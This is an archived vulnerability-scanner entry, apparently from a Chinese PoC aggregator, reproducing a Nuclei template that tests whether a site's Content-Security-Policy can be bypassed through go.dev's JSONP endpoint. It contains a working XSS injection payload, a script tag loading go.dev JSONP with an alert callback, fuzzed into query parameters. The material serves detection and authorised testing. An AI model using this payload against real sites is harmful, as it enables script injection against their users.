---
title: 'go-dev-csp-bypass: Content-Security-Policy Bypass - Go Dev'
cve: ''
severity: 中危
type: ''
vendor: ''
product: go-dev
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/go-dev-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/8NzPaY9Msx7xWyA4X7OFQ2LmO-QHoT2nBQRSXvX0gTwQhBuRUPhM7NY1u-fkOgZXR_X-tQTW_BjvBPusKK_CSa1UrmXaQxKbOVuTbDI7ZA
references:
- https://pkg.go.dev/gitlab.com/gitlab-org/vulnerability-research/foss/go-csp-evaluator/bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://pkg.go.dev/go.bryk.io/pkg/net/csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
---

# go-dev-csp-bypass: Content-Security-Policy Bypass - Go Dev

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8NzPaY9Msx7xWyA4X7OFQ2LmO-QHoT2nBQRSXvX0gTwQhBuRUPhM7NY1u-fkOgZXR_X-tQTW_BjvBPusKK_CSa1UrmXaQxKbOVuTbDI7ZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：go-dev
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: go-dev-csp-bypass

info:
  name: Content-Security-Policy Bypass - Go Dev
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,go-dev,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "go.dev"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: go_dev_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://go.dev/blog/.json?jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "go_dev_csp_xss == true"
# digest: 4b0a00483046022100a53fc8494bb70884d43188521874b6ce0bf5cc4720d9aba61a022233f8aa0478022100cbdeada09736cf4948fb7d375df162017002b4834be873d2a13b7a83c64495eb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_go-dev-csp-bypass-content-security-policy-bypass-go-dev.yaml`](../../pocs/2025/2025_go-dev-csp-bypass-content-security-policy-bypass-go-dev.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/go-dev-csp-bypass.yaml
- https://pkg.go.dev/gitlab.com/gitlab-org/vulnerability-research/foss/go-csp-evaluator/bypasses
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://pkg.go.dev/go.bryk.io/pkg/net/csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
